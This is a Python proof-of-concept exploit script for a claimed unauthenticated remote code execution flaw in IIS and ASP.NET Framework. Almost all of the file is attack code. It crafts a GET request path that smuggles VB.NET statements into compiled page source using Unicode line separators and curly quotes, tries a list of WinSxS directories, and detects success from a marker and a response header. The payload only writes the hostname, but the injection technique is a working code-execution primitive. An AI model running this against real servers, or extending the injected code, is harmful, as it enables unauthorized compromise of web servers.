#!/usr/bin/env python3
"""
 _   _                           ___ ___ ____
| \ | | ___ _ __ ___   ___  ___|_ _|_ _/ ___|
|  \| |/ _ \ '_ ` _ \ / _ \/ __|| | | |\___ \\
| |\  |  __/ | | | | |  __/\__ \| | | | ___) |
|_| \_|\___|_| |_| |_|\___||___/___|___|____/

CVE-2026-142748  |  By August Vansickle

PoC for CVE-2026-142748 (NemesIIS): unauthenticated RCE in IIS + ASP.NET Framework.

Sends one crafted GET request to a stock IIS site. VB.NET injected into the
source that ASP.NET generates for a page runs when IIS compiles that page, and
writes this marker followed by the web server's machine name:

    NEMESIIS-RCE:<hostname>

and sets a response header, X-NemesIIS: <nonce>. Either one is a hit.

Standard library only, one explicit target, no command execution.
For authorized testing only.
"""

import argparse
import hashlib
import re
import socket
import ssl
import sys
import time
import uuid
from urllib.parse import urlsplit

LS = "%E2%80%A8"  # U+2028 line separator: ends the #ExternalSource line
LQ = "%E2%80%9C"  # U+201C open VB.NET string literal, legal in Windows file names
RQ = "%E2%80%9D"  # U+201D close VB.NET string literal, legal in Windows file names

# The marker is written in two halves, so a server that only echoes the request
# URL in an error page can never produce it.
_WRITE_MARK = (
    "Write(" + LQ + "NEMESIIS-R" + RQ + ")",
    "Write(" + LQ + "CE:" + RQ + ")",
)
_WRITE_HOST = ("Write(System.Environment.MachineName)",)

# A second channel: the nonce in a response header, for sites and proxies that
# rewrite the body. The nonce is chosen by this script and appears in the URL, so
# the header is matched by name and by exact value.
_HEADER = "X-NemesIIS"

# VB.NET lines, U+2028-separated, that replace the #ExternalSource file name.
_UNIVERSAL_BODY = (
    ":" + RQ + ",1)",  # closes #ExternalSource("...",1)
    "%23If%20P=0",
    "End%20Sub",
    "Shared%20Sub%20New",
    "Dim%20r=HttpContext.Current.Response",
) + tuple("r." + line for line in _WRITE_MARK + _WRITE_HOST) + (
    "r.Headers(" + LQ + _HEADER + RQ + ")=" + LQ + "{nonce}" + RQ,
    "r.Flush",
    "r.End",
    "End%20Sub",
    "Sub%20R(__ctrl)",
    "%23Const%20P=1",
    "%23EndIf",
)

WINSXS_DIRS = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
)


# --- output helpers ----------------------------------------------------------
# ANSI escape codes only; no third-party deps.
# Auto-disabled when stdout is not a tty (file redirect, CI, etc.)
def _c(*codes):
    if sys.stdout.isatty():
        return "\033[" + ";".join(str(x) for x in codes) + "m"
    return ""

def _red(s):    return _c(31)      + s + _c(0)
def _green(s):  return _c(32)      + s + _c(0)
def _yellow(s): return _c(33)      + s + _c(0)
def _cyan(s):   return _c(36)      + s + _c(0)
def _bold(s):   return _c(1)       + s + _c(0)
def _dim(s):    return _c(2)       + s + _c(0)

SEP  = _dim("  " + "─" * 56)
SEP2 = _c(31) + "  " + "═" * 56 + _c(0)

BANNER = r"""
 _   _                           ___ ___ ____
| \ | | ___ _ __ ___   ___  ___|_ _|_ _/ ___|
|  \| |/ _ \ '_ ` _ \ / _ \/ __|| | | |\___ \
| |\  |  __/ | | | | |  __/\__ \| | | | ___) |
|_| \_|\___|_| |_| |_|\___||___/___|___|____/
"""

def _print_banner():
    print(_cyan(BANNER))
    print("  " + _cyan("CVE-2026-142748") + "  │  " + _bold("By August Vansickle"))
    print(_dim("  Unauthenticated RCE  ·  IIS + ASP.NET Framework"))
    print(_dim("  Authorized testing only"))
    print(SEP)
    print()

def _info(label, value):
    print(_dim("  ·  ") + _dim(label.ljust(10)) + _bold(value))

def _probe(i, total, name):
    idx   = _dim("[%d/%d]" % (i, total))
    short = (name[:55] + "…") if len(name) > 55 else name
    print("  " + idx + " " + _dim(short))

def _warn(msg):
    print(_yellow("  [!] ") + msg)

def _ok(msg):
    print(_green("  [+] ") + msg)

def _err(msg):
    print(_red("  [x] ") + msg)

def _print_vulnerable(hostname=None, header=None, component=None, dots=None):
    print()
    print(SEP2)
    print(_red("  ██ ") + _bold("CONFIRMED VULNERABLE") + _dim("  ──  CVE-2026-142748"))
    print(SEP2)
    if hostname:
        print(_red("  ██ ") + "  Hostname  : " + _bold(hostname))
    if header:
        print(_red("  ██ ") + "  Header    : " + _bold("X-NemesIIS: " + header))
    if component:
        print(_red("  ██ ") + "  Component : " + _dim(component))
    print(SEP2)
    print()

def _print_unconfirmed(attempts, version=None):
    print()
    print(_yellow("  " + "─" * 56))
    print(_yellow("  ??  ") + _bold("NOT CONFIRMED") + _dim("  ──  no marker returned"))
    print(_yellow("  " + "─" * 56))
    print(_yellow("  ??  ") + "Probes : " + str(attempts))
    if version:
        print(_yellow("  ??  ") + "ASP.NET: " + version)
    print(_dim("  NOT proof of patched. Confirm with an authenticated"))
    print(_dim("  System.Web.dll version check."))
    print(_yellow("  " + "─" * 56))
    print()


# --- core mechanics ----------------------------------------------------------
def path_universal(winsxs_dir, nonce, body=_UNIVERSAL_BODY):
    lines = tuple(line.replace("{nonce}", nonce) for line in body)
    return (
        "/(X(A))/" + LS.join(lines + ("'",))
        + "/..." * 8 + "/Windows/WinSxS/" + winsxs_dir
        + "/default.aspx/" + "s" * 42 + "/..?" + "\\.." * 14 + "?x"
    )


def build_request(target, path):
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("target must be an http(s) URL")
    tls = parts.scheme == "https"
    request = (
        "GET " + path + " HTTP/1.1\r\n"
        "Host: " + parts.netloc + "\r\n"
        "User-Agent: nemesiis-cve-2026-142748-poc\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode("ascii")
    return parts.hostname, parts.port or (443 if tls else 80), tls, request


def send(host, port, tls, request, timeout, insecure):
    sock = socket.create_connection((host, port), timeout=timeout)
    try:
        if tls:
            context = ssl.create_default_context()
            if insecure:
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
            sock = context.wrap_socket(sock, server_hostname=host)
        sock.settimeout(timeout)
        sock.sendall(request)
        chunks = []
        while True:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
        return b"".join(chunks)
    finally:
        sock.close()


def dechunk(body):
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out


FIXED_BUILDS = {"4.8.1": (4, 8, 9366, 0), "4.8": (4, 8, 4813, 0), "4.7": (4, 7, 4152, 0)}


def who_sent_400(body):
    if b"Invalid URL" in body:
        return "http.sys (URL rejected at driver level)"
    if len(body) <= 16 and b"Bad Request" in body:
        return "IIS bare Bad Request (patched build)"
    if b"maxUrlLength" in body:
        return "ASP.NET URL length limit"
    if b"potentially dangerous Request.Path" in body:
        return "ASP.NET invalid path character check"
    if b"Runtime Error" in body:
        return "ASP.NET application module"
    if b"nginx" in body.lower() or b"tengine" in body.lower():
        return "nginx/tengine proxy in front of IIS"
    if not body:
        return "empty body (cloud front-end or CDN rejected the URL)"
    return None


def describe_build(version):
    text = version
    try:
        parts = tuple(int(p) for p in version.split("."))
    except ValueError:
        return text + " (unclassified)"
    parts = (parts + (0, 0, 0, 0))[:4]
    if parts[:2] == (4, 8) and parts[2] >= 9000:
        line = "4.8.1"
    elif parts[:2] == (4, 8):
        line = "4.8"
    elif parts[:2] == (4, 7):
        line = "4.7"
    elif parts[:2] == (4, 6):
        return text + " (4.6 line — check installed updates manually)"
    else:
        return text + " (unclassified — affected range is 4.6.2–4.8.1)"
    if parts >= FIXED_BUILDS[line]:
        return text + " (" + line + " — Dec 2026 patch INSTALLED)"
    return text + " (" + line + " — Dec 2026 patch NOT installed)"


def attempt(host, port, tls, request, timeout, insecure, verbose, nonce=None):
    """Send the request; return a result dict."""
    response = send(host, port, tls, request, timeout, insecure)
    head, _, body = response.partition(b"\r\n\r\n")
    status_line = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "NO RESPONSE"
    if b"transfer-encoding: chunked" in head.lower():
        body = dechunk(body)
    if verbose:
        print(_dim(head.decode("latin-1")))
        print(_dim("body[%d]: %r" % (len(body), body[:400])))
    parts = status_line.split(" ")
    code = parts[1] if len(parts) > 1 and parts[1].isdigit() else None
    hostname, header_val = None, None
    found = re.search(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})", body)
    if found:
        hostname = found.group(1).decode("latin-1")
    if nonce and re.search(rb"(?im)^x-nemesiis:[ \t]*" + nonce.encode("ascii") + rb"[ \t]*\r?$", head):
        header_val = nonce
    return {
        "hit":          bool(hostname or header_val),
        "status":       code,
        "hostname":     hostname,
        "header":       header_val,
        "sender400":    who_sent_400(body) if code == "400" else None,
        "status_line":  status_line,
        "elapsed":      0.0,
    }


def runtime_build(target, timeout, insecure):
    host, port, tls, request = build_request(target, "/a%22b.aspx")
    try:
        response = send(host, port, tls, request, timeout, insecure)
    except OSError:
        return None
    found = re.search(rb"ASP\.NET Version:\s*([\d.]+)", response)
    return found.group(1).decode("ascii") if found else None


# --- main --------------------------------------------------------------------
def main():
    _print_banner()

    parser = argparse.ArgumentParser(
        description="CVE-2026-142748 (NemesIIS) PoC  |  By August Vansickle",
        formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--target",   required=True,
                        help="base URL, e.g. http://10.0.0.1")
    parser.add_argument("--winsxs",   action="append",
                        help="WinSxS component name (repeatable; replaces built-in list)")
    parser.add_argument("--nonce",    help="8 hex chars (default: random)")
    parser.add_argument("--timeout",  type=float, default=15.0)
    parser.add_argument("--insecure", action="store_true", help="skip TLS verification")
    parser.add_argument("--dry-run",  action="store_true", help="print requests, do not send")
    parser.add_argument("--verbose",  action="store_true", help="print raw response headers/body")
    args = parser.parse_args()

    if args.nonce is not None and not re.fullmatch(r"[0-9a-f]{8}", args.nonce):
        parser.error("--nonce must be 8 lowercase hex digits")

    nonce = args.nonce or uuid.uuid4().hex[:8]
    dirs  = args.winsxs or WINSXS_DIRS

    _info("Target",   args.target)
    _info("Nonce",    nonce)
    _info("Corpus",   "%d component(s)" % len(dirs))
    print(SEP)
    print()

    vulnerable    = False
    rejects       = 0
    forbidden     = 0
    attempt_count = 0

    for i, name in enumerate(dirs, 1):
        path = path_universal(name, nonce)
        host, port, tls, request = build_request(args.target, path)

        if args.dry_run:
            _info("GET",    path)
            _info("SHA256", hashlib.sha256(request).hexdigest())
            continue

        _probe(i, len(dirs), name)
        t0 = time.monotonic()

        try:
            result = attempt(host, port, tls, request, args.timeout, args.insecure,
                             args.verbose, nonce)
        except OSError as e:
            _err("Connection error: " + str(e))
            continue

        result["elapsed"] = time.monotonic() - t0
        attempt_count += 1

        if result["hit"]:
            _print_vulnerable(
                hostname  = result["hostname"],
                header    = result["header"],
                component = name,
            )
            vulnerable = True
            break

        code    = result["status"]
        elapsed = result["elapsed"]

        if code == "400":
            rejects += 1
            sender = result["sender400"]
            _warn("HTTP 400" + ("  —  " + sender if sender else ""))
        elif code == "403":
            forbidden += 1
            _warn("HTTP 403  —  request blocked")
        elif code == "500" and elapsed >= 0.25:
            _warn("HTTP 500 after %.1fs  —  compiled but VB did not run "
                  "(C# defaultLanguage?)" % elapsed)
        else:
            print(_dim("       HTTP %s" % (code or "???")))

        if rejects >= 2:
            _warn("Two consecutive 400s — stopping (URL shape rejected regardless of component)")
            break
        if forbidden >= 3:
            _warn("Three consecutive 403s — stopping (filter blocking URL shape)")
            break

    print()
    if not vulnerable and not args.dry_run:
        version = runtime_build(args.target, args.timeout, args.insecure)
        _print_unconfirmed(attempt_count, describe_build(version) if version else None)

    sys.exit(1 if vulnerable else 0)


if __name__ == "__main__":
    main()
